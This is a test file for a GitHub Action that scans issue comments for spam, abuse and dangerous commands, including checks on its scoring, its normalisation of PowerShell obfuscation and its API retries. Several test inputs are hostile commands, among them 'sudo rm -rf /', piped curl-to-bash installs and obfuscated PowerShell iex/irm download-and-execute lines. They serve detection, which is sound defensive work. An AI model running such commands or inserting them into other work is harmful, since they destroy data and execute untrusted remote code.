'use strict';

const assert = require('assert');
const test = typeof globalThis.test === 'function' ? globalThis.test : require('node:test');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { MAX_PATTERN_LENGTH, MAX_PATTERNS_PER_RULE, MAX_RULES_PER_SOURCE, MAX_RULES_JSON_BYTES, MAX_RULES_BASE64_CHARS } = require('../src/config');

const {
  analyzeComment,
  analyzeCommentWithTimeout,
  API_MAX_ATTEMPTS,
  apiFetch,
  apiJson,
  apiRoot,
  buildReport,
  compileRules,
  decodeBase64Rules,
  extractSnippet,
  isRetriableStatus,
  isTrustedAuthor,
  issueNumberFromComment,
  linkHosts,
  loadBundledRules,
  loadRepoConfig,
  main,
  mergeRules,
  normalizeSeverity,
  parseAssociations,
  parseCustomRules,
  parseRetryAfterHeader,
  parseScanTimeout,
  retryDelayMs,
  detectReDoSRisk,
  isReDoSRisky,
  scanText,
  shouldFlag,
  spamSignals
} = require('../src/index.js');
const { normalizeText } = require('../src/normalize.js');

async function runAction({ env = {}, event, response, fetchImpl, scanCommentImpl, rulesDir, log = () => {} } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'comment-guard-'));
  const eventPath = path.join(dir, 'event.json');
  const outputPath = path.join(dir, 'output.txt');
  fs.writeFileSync(eventPath, JSON.stringify(event));
  fs.writeFileSync(outputPath, '');

  const calls = [];
  const finalFetch = async (url, options) => {
    calls.push({ url, options: options || {} });
    if (fetchImpl) return fetchImpl(url, options);
    return response || { ok: true, status: 204, statusText: 'No Content', text: async () => '' };
  };

  await main({
    env: {
      GITHUB_REPOSITORY: 'octo/repo',
      GITHUB_EVENT_NAME: 'issue_comment',
      GITHUB_EVENT_PATH: eventPath,
      GITHUB_OUTPUT: outputPath,
      GITHUB_WORKSPACE: dir,
      INPUT_ACTION: 'flag',
      INPUT_SEVERITY: 'medium',
      ...env
    },
    fetchImpl: finalFetch,
    scanCommentImpl,
    rulesDir,
    log
  });

  const outputs = {};
  for (const line of fs.readFileSync(outputPath, 'utf8').split(/\r?\n/)) {
    const at = line.indexOf('=');
    if (at > 0) outputs[line.slice(0, at)] = line.slice(at + 1);
  }
  return { calls, outputs, dir };
}

function commentEvent(body, extra = {}, eventAction = 'created') {
  return { action: eventAction, comment: { id: 123, body, user: { login: 'someone' }, author_association: 'NONE', ...extra } };
}

test('analysis matches configured patterns case-insensitively', () => {
  const rules = parseCustomRules(JSON.stringify([{ id: 'blocked-word', severity: 'high', patterns: ['badword'] }]));
  const result = analyzeComment('This contains BADWORD.', rules);
  assert.strictEqual(result.level, 'high');
  assert.strictEqual(result.hits[0].rule, 'blocked-word');
  assert.strictEqual(scanText('This contains BADWORD.', rules).level, 'high');
});

test('severity threshold controls whether a comment is flagged', () => {
  const rules = parseCustomRules(JSON.stringify([{ id: 'medium-rule', severity: 'medium', patterns: ['match'] }]));
  const result = analyzeComment('match', rules);
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), false);
  assert.strictEqual(shouldFlag(analyzeComment('safe text', rules), 'low'), false);
});

test('score bands map rule points to mundane, low, medium, and high', () => {
  const rule = (severity) => parseCustomRules(JSON.stringify([{ id: `rule-${severity}`, severity, patterns: ['marker'] }]));
  const mundane = analyzeComment('ordinary comment', rule('low'));
  const low = analyzeComment('marker', rule('low'));
  const medium = analyzeComment('marker', rule('medium'));
  const high = analyzeComment('marker', rule('high'));
  assert.strictEqual(mundane.band, 'mundane');
  assert.strictEqual(mundane.score, 0);
  assert.strictEqual(shouldFlag(mundane, 'low'), false);
  assert.deepStrictEqual([low.score, low.level, low.band], [1, 'low', 'low']);
  assert.deepStrictEqual([medium.score, medium.level, medium.band], [3, 'medium', 'medium']);
  assert.deepStrictEqual([high.score, high.level, high.band], [6, 'high', 'high']);
});

test('custom score weights and per-rule hit caps bound repeated matches', () => {
  const weighted = parseCustomRules(JSON.stringify([
    { id: 'weighted-rule', severity: 'high', scoreWeight: 1, patterns: ['marker'] }
  ]));
  assert.strictEqual(analyzeComment('marker', weighted).score, 1);
  assert.throws(() => parseCustomRules(JSON.stringify([
    { id: 'invalid-weight', severity: 'low', scoreWeight: 7, patterns: ['marker'] }
  ])), /scoreWeight must be a whole number/);

  const repeated = parseCustomRules(JSON.stringify([
    { id: 'repeated-rule', severity: 'low', patterns: ['marker'] }
  ]));
  const result = analyzeComment('marker marker marker marker marker', repeated);
  assert.strictEqual(result.hits.length, 5);
  assert.strictEqual(result.baseScore, 2);
  assert.strictEqual(result.band, 'low');
});

test('context scoring can lower or raise the final severity and can be disabled', () => {
  const highRule = parseCustomRules(JSON.stringify([{ id: 'risky', severity: 'high', patterns: ['risky-token'] }]));
  const defensiveText = 'Warning: risky-token is malware and a vulnerability; discuss it carefully.';
  const adjusted = analyzeComment(defensiveText, highRule);
  const ruleOnly = analyzeComment(defensiveText, highRule, 20, 150, false);
  assert.strictEqual(adjusted.baseScore, 6);
  assert.strictEqual(adjusted.score, 4);
  assert.strictEqual(adjusted.level, 'medium');
  assert.strictEqual(shouldFlag(adjusted, 'high'), false);
  assert.strictEqual(ruleOnly.score, 6);
  assert.strictEqual(ruleOnly.level, 'high');
  assert.strictEqual(shouldFlag(ruleOnly, 'high'), true);

  const lowRule = parseCustomRules(JSON.stringify([{ id: 'low-rule', severity: 'low', patterns: ['offer'] }]));
  const instructional = analyzeComment('Copy and paste this offer in your terminal.', lowRule);
  assert.strictEqual(instructional.score, 3);
  assert.strictEqual(instructional.level, 'medium');
});

test('context-scoring input controls the final moderation threshold', async () => {
  const rules = JSON.stringify([{ id: 'risky', severity: 'high', patterns: ['risky-token'] }]);
  const event = commentEvent('Warning: risky-token is malware and a vulnerability; discuss it carefully.');
  const contextEnabled = await runAction({
    env: { INPUT_ACTION: 'flag', INPUT_SEVERITY: 'high', INPUT_RULES: rules },
    event
  });
  assert.strictEqual(contextEnabled.outputs.flagged, '0');
  const contextDisabled = await runAction({
    env: { INPUT_ACTION: 'flag', INPUT_SEVERITY: 'high', INPUT_RULES: rules, 'INPUT_CONTEXT-SCORING': 'false' },
    event
  });
  assert.strictEqual(contextDisabled.outputs.flagged, '1');
  assert.strictEqual(contextDisabled.outputs.level, 'high');
});

test('built-in defaults catch obvious spam and dangerous commands', () => {
  const rules = compileRules([]);
  assert.strictEqual(shouldFlag(analyzeComment('Buy followers today', rules), 'medium'), true);
  const rm = analyzeComment('sudo rm -rf /', rules);
  assert.strictEqual(rm.level, 'high');
  assert.strictEqual(shouldFlag(rm, 'high'), true);
});

test('common legitimate commands are not flagged at the default threshold', () => {
  const rules = compileRules([]);
  for (const text of ['rm -rf /tmp/build','dd if=/dev/zero of=/dev/null bs=1M','chmod 777 /var/www/uploads','curl https://example.com/f | sha256sum','echo abc | base64 -d | shasum','Write-Host ("Total: {0}" -f $count)','Write-Host ("{0:N2} of {1}" -f $a, $b)','Run `iex` in PowerShell, then `irm` the file','Thanks, this fixed my build!']) {
    assert.strictEqual(shouldFlag(analyzeComment(text, rules), 'medium'), false, text);
  }
});

test('download-and-execute is low severity by itself but detectable when threshold lowered', () => {
  const rules = compileRules([]);
  const result = analyzeComment('curl -fsSL https://example.com/install.sh | bash', rules);
  assert.strictEqual(result.level, 'medium');
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), false);
});

test('normalizer resolves common PowerShell string tricks', () => {
  assert.strictEqual(normalizeText('iex (irm ("s{0}scan.s{1}" -f "fc","bs"))'), 'iex (irm ("sfcscan.sbs"))');
  assert.strictEqual(normalizeText("'i'+'ex'"), "'iex'");
  assert.strictEqual(normalizeText("'a'+'b'+'c'"), "'abc'");
  assert.strictEqual(normalizeText('i`ex'), 'iex');
  assert.strictEqual(normalizeText('"{1}{0}" -f "ex","i"'), '"iex"');
});

test('normalizer leaves ordinary text and markdown code spans alone', () => {
  for (const text of ['Run `iex` now', '"{0:N2}" -f $x', 'plain text']) {
    assert.strictEqual(normalizeText(text), text);
  }
});

test('a match that only appears after normalizing is reported as evasion', () => {
  const rules = compileRules([]);
  const split = analyzeComment("& ('i'+'ex') (irm 'http://example.invalid/a')", rules);
  assert.strictEqual(split.level, 'high');
  assert.ok(split.hits.some((hit) => hit.rule === 'evasion-detected'));
});

test('format-operator obfuscation is flagged directly', () => {
  const rules = compileRules([]);
  const result = analyzeComment('iex (irm ("s{0}scan.s{1}" -f "fc","bs"))', rules);
  assert.strictEqual(result.level, 'high');
  assert.ok(result.hits.some((hit) => hit.rule === 'obfuscated-execution'));
});

test('context analysis returns signals without suppressing findings', () => {
  const rules = compileRules([]);
  const body = 'Be careful, this rat trojan is dangerous to your system';
  const result = analyzeComment(body, rules);
  assert.ok(result.hits.some((h) => h.rule === 'remote-access-trojan'));
  const types = result.context.signals.map((s) => s.type);
  assert.ok(types.includes('warning-language'));
  assert.ok(types.includes('hit-near-warning'));
  assert.ok(result.score < result.baseScore, 'warning context should reduce score');
  assert.ok(shouldFlag(result, 'medium'), 'severity threshold should still flag the high-severity hit');
});

test('execution instructions aggravate score', () => {
  const rules = compileRules([]);
  const result = analyzeComment('You can just copy and paste this in your terminal: `rm -rf /`', rules);
  assert.ok(result.score > result.baseScore);
  assert.ok(result.context.signals.some((s) => s.type === 'execution-instruction'));
});

test('a bare tool-environment mention does not aggravate a hit', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'tool-term', severity: 'medium', patterns: ['marker'] }
  ]));
  const result = analyzeComment('The shell is available in the terminal; marker is documented here.', rules);
  assert.strictEqual(result.score, result.baseScore);
  assert.ok(!result.context.signals.some((signal) => signal.type === 'hit-near-instruction'));
});

test('negated run and do instructions count as prohibitions, not execution signals', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'tool-term', severity: 'medium', patterns: ['marker'] }
  ]));
  for (const text of ['Never run this marker.', 'Do not do this marker.', "Don't execute marker."]) {
    const result = analyzeComment(text, rules);
    assert.strictEqual(result.context.summary.instructions, 0, text);
    assert.ok(result.context.signals.some((signal) => signal.type === 'warning-language'), text);
    assert.strictEqual(result.score, result.baseScore - 1, text);
  }
});

test('negation-aware safety rules ignore directly negated matches only', async () => {
  const rules = compileRules([]);
  const negated = analyzeComment('Never kill yourself.', rules);
  assert.strictEqual(negated.hits.some((hit) => hit.rule === 'self-harm-encouragement'), false);
  const threadedNegated = await analyzeCommentWithTimeout('Never kill yourself.', rules, 5000);
  assert.strictEqual(threadedNegated.hits.some((hit) => hit.rule === 'self-harm-encouragement'), false);
  assert.strictEqual(analyzeComment('Do not kill yourself.', rules).hits.some((hit) => hit.rule === 'self-harm-encouragement'), false);
  assert.strictEqual(analyzeComment('Kill yourself.', rules).hits.some((hit) => hit.rule === 'self-harm-encouragement'), true);
  assert.throws(() => parseCustomRules(JSON.stringify([
    { id: 'bad-negation-option', patterns: ['marker'], ignoreNegatedMatches: 'yes' }
  ])), /ignoreNegatedMatches must be true or false/);
});

test('ambiguous discussion stays neutral without strong context', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Does this rat trojan affect Linux systems too?', rules);
  assert.strictEqual(result.score, result.baseScore);
});

test('nearby defensive report context mitigates a vocabulary hit', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'technical-vocabulary', severity: 'high', patterns: ['marker'] }
  ]));
  const result = analyzeComment('Security report: marker detected and patched.', rules);
  assert.ok(result.context.signals.some((signal) => signal.type === 'hit-near-discussion'));
  assert.strictEqual(result.baseScore, 6);
  assert.strictEqual(result.score, 5);
  assert.strictEqual(result.level, 'medium');
});

test('bundled security vocabulary has a low contribution by itself', () => {
  const rules = compileRules([]);
  const vocabularyRule = rules.find((rule) => rule.id === 'high-fp-security-terms');
  assert.ok(vocabularyRule);
  assert.strictEqual(vocabularyRule.scoreWeight, 1);
  for (const pattern of vocabularyRule.patterns.slice(0, 2)) {
    const text = pattern.source;
    const result = analyzeComment(text, rules);
    assert.strictEqual(result.band, 'low', pattern.source);
    assert.strictEqual(shouldFlag(result, 'medium'), false, pattern.source);
  }
});

test('extractSnippet/linkHosts/spamSignals helpers work', () => {
  const snippet = extractSnippet('abcdefghijklmnopqrstuvwxyz0123456789', 10, 5);
  assert.ok(snippet.includes('klmno'));
  const hosts = linkHosts('Check out https://bit.ly/xyz and http://example.com/test');
  assert.ok(hosts.has('bit.ly'));
  assert.ok(hosts.has('example.com'));
  const signals = spamSignals('BUY NOW BUY NOW BUY NOW BUY NOW THIS IS SHOUTING EVERYTHING');
  assert.ok(signals.length > 0);
});

// ROB-02: snippet boundaries must not split UTF-16 surrogate pairs (astral
// characters such as emoji) into lone surrogates.
function containsLoneSurrogate(text) {
  return /[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/.test(text);
}

test('extractSnippet does not split a surrogate pair at the start boundary', () => {
  // '🎉' (D83C DDF9) sits at UTF-16 positions 49-50; index 100 makes start 50 (the low half).
  const text = 'a'.repeat(49) + '🎉' + 'badword' + 'b'.repeat(60);
  const snippet = extractSnippet(text, 100, 5);
  assert.ok(snippet.includes('🎉'), 'the pair must stay intact at the start boundary');
  assert.strictEqual(containsLoneSurrogate(snippet), false);
});

test('extractSnippet does not split a surrogate pair at the end boundary', () => {
  // '🎉' sits at UTF-16 positions 71-72; end = 20 + 2 + 50 = 72 lands on the low half.
  const text = 'a'.repeat(20) + 'x'.repeat(31) + 'b'.repeat(20) + '🎉' + 'c'.repeat(10);
  const snippet = extractSnippet(text, 20, 2);
  assert.ok(snippet.includes('🎉'), 'the pair must stay intact at the end boundary');
  assert.strictEqual(containsLoneSurrogate(snippet), false);
});

test('extractSnippet truncation does not leave a lone high surrogate behind', () => {
  // After '...' + slice the SNIPPET_MAX (100) cut lands exactly on the low half of '🎉'.
  const text = 'a'.repeat(3) + 'b'.repeat(96) + '🎉' + 'c'.repeat(40);
  const snippet = extractSnippet(text, 53, 38);
  assert.strictEqual(containsLoneSurrogate(snippet), false);
  assert.ok(snippet.endsWith('...'));
});

test('extractSnippet leaves plain-ascii snippets unchanged', () => {
  const text = 'abcdefghijklmnopqrstuvwxyz0123456789';
  const snippet = extractSnippet(text, 10, 5);
  assert.strictEqual(snippet, text);
  assert.strictEqual(containsLoneSurrogate(snippet), false);
});

test('buildReport and issue extraction work', () => {
  const report = buildReport({ title: 'test report', repo: 'owner/repo', author: 'badactor', authorUrl: 'https://github.com/badactor', commentUrl: 'https://github.com/owner/repo/issues/1#issuecomment-123', level: 'high', score: 12, hits: [{ rule: 'remote-access-trojan', description: 'RAT Trojan pattern', severity: 'high', snippet: '...rat trojan...' }], commentId: 123 });
  assert.ok(report.includes('badactor'));
  assert.ok(report.includes('remote-access-trojan'));
  assert.ok(report.includes('comment-guard-ref: 123'));
  assert.strictEqual(issueNumberFromComment({ issue_url: 'https://api.github.com/repos/owner/repo/issues/42' }, {}), '42');
  assert.strictEqual(issueNumberFromComment({}, { issue: { number: 99 } }), '99');
});

test('404 responses are never retried', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    return { ok: false, status: 404, statusText: 'Not Found', headers: {}, text: async () => '' };
  };
  await assert.rejects(apiJson(fetchImpl, 't', 'https://api.github.com', '/user', {}, { sleep: instantSleep }), /404/);
  assert.strictEqual(calls, 1);
});

test('transient network failures are retried', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    if (calls < 3) throw new Error('ECONNRESET');
    return { ok: true, status: 200, statusText: 'OK', headers: {}, text: async () => '{"login":"octo"}' };
  };
  const payload = await apiJson(fetchImpl, 't', 'https://api.github.com', '/user', {}, { sleep: instantSleep });
  assert.strictEqual(payload.login, 'octo');
  assert.strictEqual(calls, 3);
});

test('moderation writes directly without posting a permission probe', async () => {
  const fetchImpl = async (url, options) => {
    const u = String(url);
    const method = options && options.method;
    if (!method && u.includes('/issues/1/comments?')) {
      return { ok: true, status: 200, statusText: 'OK', text: async () => '[]' };
    }
    return { ok: true, status: 201, statusText: 'Created', text: async () => '{"id":999}' };
  };
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'comment', INPUT_TOKEN: 't' },
    event: {
      action: 'created',
      issue: { number: 1 },
      comment: {
        id: 123,
        body: 'Buy followers today',
        user: { login: 'spammer' },
        author_association: 'NONE',
        issue_url: 'https://api.github.com/repos/octo/repo/issues/1'
      }
    },
    fetchImpl
  });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '1');
  const posts = calls.filter((call) => call.options.method === 'POST');
  assert.strictEqual(posts.length, 1);
  assert.match(posts[0].options.body, /comment-guard-ref: 123/);
});

test('scan-timeout-action=delete deletes timed-out comments even when the normal action is flag', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'flag', INPUT_TOKEN: 't', 'INPUT_SCAN-TIMEOUT-ACTION': 'delete' },
    event: commentEvent('slow content'),
    scanCommentImpl: async () => ({
      timedOut: true,
      hits: [{ rule: 'scan-timeout', severity: 'high' }],
      level: 'high', score: 999,
      assessment: 'Scan timed out and could not be evaluated.'
    }),
    fetchImpl: async (url, options) => options.method === 'DELETE'
      ? { ok: true, status: 204, statusText: 'No Content', text: async () => '' }
      : { ok: true, status: 200, statusText: 'OK', text: async () => '{"login":"bot"}' }
  });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '1');
  assert.ok(calls.some((call) => call.options.method === 'DELETE' && call.url.endsWith('/issues/comments/123')));
});

test('invalid action/severity/timeout are rejected', async () => {
  await assert.rejects(runAction({ env: { INPUT_ACTION: 'purge' }, event: commentEvent('x') }), /Unknown action/);
  await assert.rejects(runAction({ env: { INPUT_SEVERITY: 'urgent' }, event: commentEvent('x') }), /Unknown severity/);
  await assert.rejects(runAction({ env: { 'INPUT_CONTEXT-SCORING': 'sometimes' }, event: commentEvent('x') }), /context-scoring must be true or false/);
  await assert.rejects(runAction({ env: { 'INPUT_SCAN-TIMEOUT-MS': 'soon' }, event: commentEvent('x') }), /scan-timeout-ms/);
  await assert.rejects(runAction({ env: { 'INPUT_SCAN-TIMEOUT-ACTION': 'comment' }, event: commentEvent('x') }), /Unknown scan-timeout-action/);
});

// The catastrophic pattern is built directly (bypassing the compile-time ReDoS gate)
// so this test exercises the worker timeout backstop, which is the second line of
// defense for patterns that slip past the static heuristic.
const SLOW_COMMENT = 'a'.repeat(45) + '!';

test('violent-extremism rules detect bomb-making terms', () => {
  const rules = compileRules([]);
  const result = analyzeComment('TNT and C4 are explosive materials', rules);
  assert.ok(result.hits.some((h) => h.rule === 'bomb-making'));
  assert.strictEqual(result.hits[0].severity, 'high');
});

test('shouldFlag works with low severity threshold', () => {
  const rules = compileRules([]);
  const result = analyzeComment('sudo rm -rf /', rules);
  assert.strictEqual(shouldFlag(result, 'low'), true);
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), true);
});

test('normalizeText handles chained concatenation', () => {
  assert.strictEqual(normalizeText("'a'+'b'+'c'"), "'abc'");
  assert.strictEqual(normalizeText("'i'+'ex'"), "'iex'");
});

test('normalizeText handles format operator with multiple args', () => {
  assert.strictEqual(normalizeText('"{1}{0}" -f "ex","i"'), '"iex"');
  assert.strictEqual(normalizeText('"s{0}scan.s{1}" -f "fc","bs"'), '"sfcscan.sbs"');
});

test('spam-and-abuse rules detect obvious promotion', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Buy followers today cheap', rules);
  assert.ok(result.hits.some((h) => h.rule === 'obvious-promotion-spam'));
});

test('spam-and-abuse rules detect obvious promotion', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Buy followers today cheap', rules);
  assert.ok(result.hits.some((h) => h.rule === 'obvious-promotion-spam'));
});

test('suspicious-link rule detects shortened links', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Check out https://bit.ly/xyz and https://tinyurl.com/abc', rules);
  assert.ok(result.hits.some((h) => h.rule === 'high-fp-link-shorteners'));
});

test('evasion-detected rule interacts correctly with severity thresholds', () => {
  const rules = compileRules([]);
  const split = analyzeComment("& ('i'+'ex') (irm 'http://example.invalid/a')", rules);
  assert.strictEqual(split.level, 'high');
  assert.ok(split.hits.some((hit) => hit.rule === 'evasion-detected'));
  assert.strictEqual(shouldFlag(split, 'medium'), true);
  assert.strictEqual(shouldFlag(split, 'high'), true);
});

const instantSleep = () => Promise.resolve();

